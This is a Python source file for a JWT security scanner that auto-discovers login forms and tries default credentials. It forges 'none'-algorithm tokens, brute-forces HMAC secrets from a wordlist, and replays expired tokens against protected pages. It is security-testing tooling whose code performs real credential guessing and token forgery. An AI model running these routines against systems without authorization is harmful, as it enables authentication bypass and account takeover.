"""
JWT Vulnerability Scanner — V-8 Pro Edition.

Detects:
- None algorithm attack (forge tokens without key)
- Weak signing secrets (brute-force HMAC keys)
- Algorithm confusion (RS256 → HS256)
- Expired token acceptance

Intelligence:
- Auto-discovers login forms and authenticates with common creds
- Extracts JWT from cookies (not just response headers)
- Tests forged tokens via both cookies AND Authorization header
"""

import asyncio
import base64
import json
import logging
import re
from concurrent.futures import ProcessPoolExecutor
from typing import Any, Dict, List, Optional
from urllib.parse import urljoin

from src.core.scanner_base import BaseScanner, Vulnerability, Severity
from src.services.token_analyzer import detect_token_type, get_token_claims, is_token_expired

logger = logging.getLogger(__name__)


# Common credentials for auto-login
COMMON_CREDS = [
    ("admin", "admin123"), ("admin", "admin"), ("admin", "password"),
    ("test", "test"), ("user", "password"), ("admin", "123456"),
    ("user", "user"), ("demo", "demo"),
]


class JWTScanner(BaseScanner):
    """Scanner for JWT security vulnerabilities."""

    _pool = None

    @classmethod
    def get_pool(cls):
        if cls._pool is None:
            cls._pool = ProcessPoolExecutor(max_workers=4)
        return cls._pool

    def __init__(self, config=None, client=None):
        super().__init__(config, client)
        self.name = "JWT Security Scanner"
        from src.utils.rate_limiter import SmartRateLimiter, RateLimitConfig
        rl_config = RateLimitConfig(min_delay=0.3, max_delay=0.8, jitter=True)
        self.rate_limiter = SmartRateLimiter(config=rl_config)

    async def scan(self, url: str, param_list: Optional[List[str]] = None) -> List[Vulnerability]:
        """Main scan: discover JWT tokens and test them."""
        logger.info(f"[JWT] Starting JWT scan on {url}")
        findings: List[Vulnerability] = []

        # ── Strategy 0: Extract JWT from configured auth_cookie / auth_header ──
        tokens: List[Dict[str, Any]] = []
        jwt_re = re.compile(r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*')
        auth_cookie = getattr(self.config, "auth_cookie", None) if self.config else None
        if auth_cookie:
            for part in str(auth_cookie).split(";"):
                if "=" in part:
                    cname, cval = part.strip().split("=", 1)
                    m = jwt_re.search(cval)
                    if m:
                        tokens.append({"token": m.group(0), "location": "cookie", "cookie_name": cname.strip(), "test_url": url})
        auth_header = getattr(self.config, "auth_header", None) if self.config else None
        if auth_header:
            m = jwt_re.search(str(auth_header))
            if m:
                tokens.append({"token": m.group(0), "location": "header", "cookie_name": "", "test_url": url})
        # Also inspect cookies/headers set on self.client by auto-auth
        if self.client is not None:
            for attr in ("cookies", "_cookies"):
                jar = getattr(self.client, attr, None)
                if jar and hasattr(jar, "items"):
                    for cname, cval in jar.items():
                        m = jwt_re.search(str(cval))
                        if m:
                            tokens.append({"token": m.group(0), "location": "cookie", "cookie_name": str(cname), "test_url": url})
            base_c = getattr(self.client, "_base_client", None)
            inner_c = getattr(base_c, "_client", None) if base_c else None
            if inner_c is not None:
                for cname, cval in getattr(inner_c, "cookies", {}).items():
                    m = jwt_re.search(str(cval))
                    if m:
                        tokens.append({"token": m.group(0), "location": "cookie", "cookie_name": str(cname), "test_url": url})
                auth_h = getattr(inner_c, "headers", {}).get("authorization") or getattr(inner_c, "headers", {}).get("Authorization")
                if auth_h:
                    m = jwt_re.search(str(auth_h))
                    if m:
                        tokens.append({"token": m.group(0), "location": "header", "cookie_name": "", "test_url": url})

        # ── Strategy 1: Extract JWT from response headers/body ──
        tokens.extend(await self._extract_tokens_from_response(url))

        # ── Strategy 2: Try to login and get JWT from cookies ──
        login_tokens = await self._try_login_for_jwt(url)
        tokens.extend(login_tokens)

        if not tokens:
            logger.info("[JWT] No JWT tokens found")
            return findings

        logger.info(f"[JWT] Found {len(tokens)} JWT tokens to test")

        # Test each token
        for token_info in tokens:
            token = token_info["token"]
            location = token_info["location"]     # "cookie", "header", "body"
            cookie_name = token_info.get("cookie_name", "")
            test_url = token_info.get("test_url", url)

            # Test none algorithm
            vuln = await self._test_none_algorithm(test_url, token, location, cookie_name)
            if vuln:
                findings.append(vuln)
                await self._save_finding(vuln)

            # Test weak secrets
            vuln = await self._test_weak_keys(test_url, token, location, cookie_name)
            if vuln:
                findings.append(vuln)
                await self._save_finding(vuln)

            # Test algorithm confusion
            vuln = await self._test_algorithm_confusion(test_url, token)
            if vuln:
                findings.append(vuln)
                await self._save_finding(vuln)

            # Test expired token acceptance
            vuln = await self._test_expired_token(test_url, token, location, cookie_name)
            if vuln:
                findings.append(vuln)
                await self._save_finding(vuln)

        return findings

    # ────────────────────────────────────────────────────────────
    # Token Discovery
    # ────────────────────────────────────────────────────────────

    async def _extract_tokens_from_response(self, url: str) -> List[Dict]:
        """Extract JWT tokens from response headers, cookies, and body."""
        tokens = []
        try:
            async with self.rate_limiter:
                resp = await self.client.get(url, follow_redirects=True, max_redirects=3)

            # Check Authorization header
            auth = resp.headers.get("Authorization", "") if resp.headers else ""
            if "Bearer " in auth:
                tok = auth.replace("Bearer ", "").strip()
                if self._is_jwt(tok):
                    tokens.append({"token": tok, "location": "header", "test_url": url})

            # Check Set-Cookie headers
            for hdr_name in ("set-cookie", "Set-Cookie"):
                cookie_val = resp.headers.get(hdr_name, "") if resp.headers else ""
                if cookie_val:
                    tokens.extend(self._extract_jwt_from_cookie_header(cookie_val, url))

            # Check response body (JSON APIs)
            try:
                body = resp.json() if resp else None
                if body:
                    tokens.extend(self._extract_from_dict(body, url))
            except Exception:
                pass

        except Exception as e:
            logger.debug(f"[JWT] Token extraction failed: {e}")

        return tokens

    async def _try_login_for_jwt(self, url: str) -> List[Dict]:
        """Try to authenticate to get JWT tokens from cookies."""
        tokens = []

        try:
            # Discover login forms
            resp = await self.client.get(url, vuln_type="jwt")
            if not resp or not resp.text:
                return tokens

            # Find login-like pages from links
            login_urls = set()
            for link in re.findall(r'href=["\']([^"\'#]+)["\']', resp.text, re.I):
                full = urljoin(url, link.strip())
                if any(kw in full.lower() for kw in ('login', 'signin', 'auth', 'session')):
                    login_urls.add(full)

            # Also try common login paths
            from urllib.parse import urlparse
            parsed = urlparse(url)
            base = f"{parsed.scheme}://{parsed.netloc}"
            for path in ["/login", "/signin", "/api/auth", "/auth/login"]:
                login_urls.add(f"{base}{path}")

            for login_url in login_urls:
                forms = await self._discover_login_form(login_url)
                for form_url, form_inputs, user_field, pass_field in forms:
                    for username, password in COMMON_CREDS:
                        jwt_token = await self._attempt_login(
                            form_url, form_inputs, user_field, pass_field,
                            username, password, login_url
                        )
                        if jwt_token:
                            tokens.append(jwt_token)
                            return tokens  # One token is enough

        except Exception as e:
            logger.debug(f"[JWT] Login attempt failed: {e}")

        return tokens

    async def _discover_login_form(self, login_url: str) -> list:
        """Discover login forms on a page. Returns [(action_url, inputs, user_field, pass_field)]."""
        results = []
        try:
            resp = await self.client.get(login_url, vuln_type="jwt")
            if not resp or not resp.text:
                return results

            for fm in re.finditer(r'<form\b[^>]*>(.*?)</form>', resp.text, re.I | re.S):
                form_tag = fm.group(0)
                form_body = fm.group(1)

                mm = re.search(r'method=["\']([^"\']*)["\']', form_tag, re.I)
                method = mm.group(1).upper() if mm else "GET"
                if method != "POST":
                    continue

                am = re.search(r'action=["\']([^"\']*)["\']', form_tag, re.I)
                action = am.group(1) if am else ""
                action_url = urljoin(login_url, action) if action else login_url

                inputs = {}
                for inp in re.finditer(r'<input\b[^>]*>', form_body, re.I):
                    ih = inp.group(0)
                    nm = re.search(r'name=["\']([^"\']+)["\']', ih, re.I)
                    if not nm:
                        continue
                    name = nm.group(1)
                    vm = re.search(r'value=["\']([^"\']*)["\']', ih, re.I)
                    inputs[name] = vm.group(1) if vm else ""

                user_fields = [k for k in inputs if k.lower() in
                              ("username", "user", "email", "login", "name")]
                pass_fields = [k for k in inputs if k.lower() in
                              ("password", "pass", "pwd", "passwd")]

                if user_fields and pass_fields:
                    results.append((action_url, inputs, user_fields[0], pass_fields[0]))

        except Exception:
            pass
        return results

    async def _attempt_login(self, form_url, inputs, user_field, pass_field,
                            username, password, test_url) -> Optional[Dict]:
        """Try to login and extract JWT from response cookies."""
        try:
            data = dict(inputs)
            data[user_field] = username
            data[pass_field] = password

            async with self.rate_limiter:
                resp = await self.client.post(form_url, data=data, vuln_type="jwt")

            if not resp:
                return None

            # Check Set-Cookie for JWT
            for hdr in ("set-cookie", "Set-Cookie"):
                cookie_val = resp.headers.get(hdr, "") if resp.headers else ""
                if cookie_val:
                    jwt_tokens = self._extract_jwt_from_cookie_header(cookie_val, test_url)
                    if jwt_tokens:
                        logger.info(f"[JWT] Got JWT via login as '{username}' at {form_url}")
                        return jwt_tokens[0]

            # Check body for token
            try:
                body = resp.json()
                if body:
                    tokens = self._extract_from_dict(body, test_url)
                    if tokens:
                        return tokens[0]
            except Exception:
                pass

        except Exception:
            pass
        return None

    # ────────────────────────────────────────────────────────────
    # Token Testing
    # ────────────────────────────────────────────────────────────

    async def _test_none_algorithm(self, url, token, location, cookie_name) -> Optional[Vulnerability]:
        """Test for 'none' algorithm vulnerability."""
        try:
            parts = token.split(".")
            if len(parts) != 3:
                return None

            header = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
            payload = json.loads(base64.urlsafe_b64decode(parts[1] + "=="))

            # Forge token with alg:none
            header["alg"] = "none"
            h = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip("=")
            p = base64.urlsafe_b64encode(json.dumps(payload).encode()).decode().rstrip("=")
            none_token = f"{h}.{p}."

            # Send forged token
            async with self.rate_limiter:
                if location == "cookie" and cookie_name:
                    resp = await self.client.get(
                        url, headers={"Cookie": f"{cookie_name}={none_token}"},
                        vuln_type="jwt"
                    )
                else:
                    resp = await self.client.get(
                        url, headers={"Authorization": f"Bearer {none_token}"},
                        vuln_type="jwt"
                    )

            if resp and resp.status_code < 400:
                # Verify it's not just a public page
                # Try a protected endpoint
                protected_ok = await self._verify_auth_bypass(url, none_token, location, cookie_name)
                if protected_ok:
                    return Vulnerability(
                        vuln_type="JWT None Algorithm",
                        url=url,
                        severity=Severity.CRITICAL,
                        confidence=0.95,
                        description="Server accepts JWT with 'none' algorithm — tokens can be forged without the secret key",
                        evidence=f"Forged token accepted: alg=none, payload={json.dumps(payload)[:100]}",
                        param="token",
                        payload=none_token[:80] + "...",
                        extra_data={
                            "vulnerability": "JWT None Algorithm",
                            "location": location,
                            "cookie_name": cookie_name,
                            "impact": "Full authentication bypass — forge any user token",
                        }
                    )
        except Exception as e:
            logger.debug(f"[JWT] None algorithm test failed: {e}")
        return None

    async def _verify_auth_bypass(self, url, forged_token, location, cookie_name) -> bool:
        """Verify the forged token actually grants access to a protected page."""
        from urllib.parse import urlparse
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        protected_paths = ["/dashboard", "/admin", "/settings", "/profile", "/api/profile/1", "/account"]
        for path in protected_paths:
            try:
                check_url = f"{base}{path}"
                if location == "cookie" and cookie_name:
                    resp = await self.client.get(
                        check_url, headers={"Cookie": f"{cookie_name}={forged_token}"},
                        vuln_type="jwt"
                    )
                else:
                    resp = await self.client.get(
                        check_url, headers={"Authorization": f"Bearer {forged_token}"},
                        vuln_type="jwt"
                    )
                if resp and resp.status_code == 200:
                    # Check we're not just on a login page
                    if resp.text and "login" not in resp.text.lower()[:500]:
                        return True
            except Exception:
                continue
        return False

    async def _test_weak_keys(self, url, token, location, cookie_name) -> Optional[Vulnerability]:
        """Test for weak signing keys via brute-force."""
        try:
            parts = token.split(".")
            if len(parts) != 3:
                return None

            header = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
            alg = header.get("alg", "HS256")

            if not alg.startswith("HS"):
                return None

            weak_secrets = [
                "secret", "password", "123456", "key", "jwt", "", "123", "1234", "12345",
                "admin", "test", "demo", "signature", "auth", "token", "supersecret",
                "changeme", "qwerty", "api", "private", "public", "app", "application",
                "secret123", "password123", "key123", "token123", "auth123", "jwt123",
                "secretkey", "mysecret", "verysecret", "topsecret", "thekey", "mykey",
                "supersecretkey", "supersecretkey123", "secretkey123", "mysecretkey",
                "serverkey", "clientkey", "apikey", "devkey", "prodkey", "testkey",
                "defaultkey", "securekey", "insecurekey", "privatekey", "signingkey",
                "masterkey", "adminkey", "accesskey", "authkey", "tokenkey", "jwtkey",
                "12345678", "123456789", "abc123", "letmein", "welcome", "admin123",
                "root123", "user123", "hello", "world", "foobar", "asdf", "zxcv",
                "django", "flask", "express", "rails", "spring", "laravel",
                "database", "sql", "nosql", "config",
            ]

            # Load external wordlist if configured
            if hasattr(self.settings, 'wordlist_path') and self.settings and self.settings.wordlist_path:
                try:
                    with open(self.settings.wordlist_path, 'r', errors='ignore') as f:
                        extra = [line.strip() for line in f if line.strip()][:10000]
                        weak_secrets.extend(extra)
                except Exception:
                    pass

            # Deduplicate
            seen = set()
            unique = []
            for s in weak_secrets:
                if s not in seen:
                    seen.add(s)
                    unique.append(s)

            logger.debug(f"[JWT] Testing {len(unique)} secrets")

            def brute_force_worker(secrets, token_parts, algorithm):
                import hmac
                import hashlib
                message = f"{token_parts[0]}.{token_parts[1]}".encode()
                hash_alg = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}.get(algorithm)
                if not hash_alg:
                    return None
                for secret in secrets:
                    sig = hmac.new(secret.encode(), message, hash_alg).digest()
                    encoded_sig = base64.urlsafe_b64encode(sig).decode().rstrip("=")
                    if encoded_sig == token_parts[2]:
                        return secret
                return None

            if len(unique) > 100:
                loop = asyncio.get_running_loop()
                cracked = await loop.run_in_executor(self.get_pool(), brute_force_worker, unique, parts, alg)
            else:
                cracked = brute_force_worker(unique, parts, alg)

            if cracked:
                return Vulnerability(
                    vuln_type="JWT Weak Secret Key",
                    url=url,
                    severity=Severity.CRITICAL,
                    confidence=1.0,
                    description=f"JWT signed with weak/guessable secret: '{cracked}'",
                    evidence=f"Secret cracked: '{cracked}' (algorithm: {alg})",
                    param="token",
                    payload=f"Secret: {cracked}",
                    extra_data={
                        "vulnerability": "JWT Weak Secret Key",
                        "cracked_secret": cracked,
                        "algorithm": alg,
                        "location": location,
                        "impact": "Attacker can forge valid tokens for any user",
                    }
                )

        except Exception as e:
            logger.debug(f"[JWT] Weak key test failed: {e}")
        return None

    async def _test_algorithm_confusion(self, url, token) -> Optional[Vulnerability]:
        """Test for RS256→HS256 algorithm confusion."""
        try:
            parts = token.split(".")
            if len(parts) != 3:
                return None
            header = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
            if header.get("alg") == "RS256":
                return Vulnerability(
                    vuln_type="JWT Algorithm Confusion Risk",
                    url=url,
                    severity=Severity.HIGH,
                    confidence=0.6,
                    description="Token uses RS256 — potential RS256→HS256 confusion attack if public key is known",
                    evidence="Token algorithm: RS256",
                    param="token",
                    extra_data={"vulnerability": "JWT Algorithm Confusion", "impact": "Token forgery if public key exposed"}
                )
        except Exception:
            pass
        return None

    async def _test_expired_token(self, url, token, location, cookie_name) -> Optional[Vulnerability]:
        """Test if server accepts expired tokens."""
        try:
            if not is_token_expired(token):
                return None

            async with self.rate_limiter:
                if location == "cookie" and cookie_name:
                    resp = await self.client.get(url, headers={"Cookie": f"{cookie_name}={token}"}, vuln_type="jwt")
                else:
                    resp = await self.client.get(url, headers={"Authorization": f"Bearer {token}"}, vuln_type="jwt")

            if resp and resp.status_code < 400:
                claims = get_token_claims(token)
                return Vulnerability(
                    vuln_type="Expired JWT Accepted",
                    url=url,
                    severity=Severity.HIGH,
                    confidence=0.85,
                    description="Server accepts expired JWT tokens",
                    evidence=f"Expired token accepted (exp: {claims.get('exp', 'unknown')})",
                    param="token",
                    extra_data={"vulnerability": "Expired JWT", "impact": "Session management compromised"}
                )
        except Exception:
            pass
        return None

    # ────────────────────────────────────────────────────────────
    # Helpers
    # ────────────────────────────────────────────────────────────

    def _is_jwt(self, token: str) -> bool:
        """Quick check if a string looks like a JWT."""
        parts = token.split(".")
        if len(parts) != 3:
            return False
        try:
            base64.urlsafe_b64decode(parts[0] + "==")
            base64.urlsafe_b64decode(parts[1] + "==")
            return True
        except Exception:
            return False

    def _extract_jwt_from_cookie_header(self, cookie_header: str, test_url: str) -> List[Dict]:
        """Extract JWT tokens from a Set-Cookie header value."""
        tokens = []
        # Handle multiple Set-Cookie values (might be comma-separated)
        for cookie_pair in cookie_header.split(','):
            cookie_pair = cookie_pair.strip()
            if '=' not in cookie_pair:
                continue
            main_part = cookie_pair.split(';')[0].strip()
            if '=' not in main_part:
                continue
            name, value = main_part.split('=', 1)
            name = name.strip()
            value = value.strip()
            if self._is_jwt(value):
                tokens.append({
                    "token": value, "location": "cookie",
                    "cookie_name": name, "test_url": test_url,
                })
        return tokens

    def _extract_from_dict(self, data: Any, test_url: str) -> List[Dict]:
        """Recursively extract JWT tokens from dict/list."""
        tokens = []
        if isinstance(data, dict):
            for key, val in data.items():
                if isinstance(val, str) and len(val) > 50 and self._is_jwt(val):
                    tokens.append({"token": val, "location": "body", "test_url": test_url})
                else:
                    tokens.extend(self._extract_from_dict(val, test_url))
        elif isinstance(data, list):
            for item in data:
                tokens.extend(self._extract_from_dict(item, test_url))
        return tokens

    async def _save_finding(self, vuln: Vulnerability) -> None:
        """Report finding via base class."""
        self.report_finding(vuln)
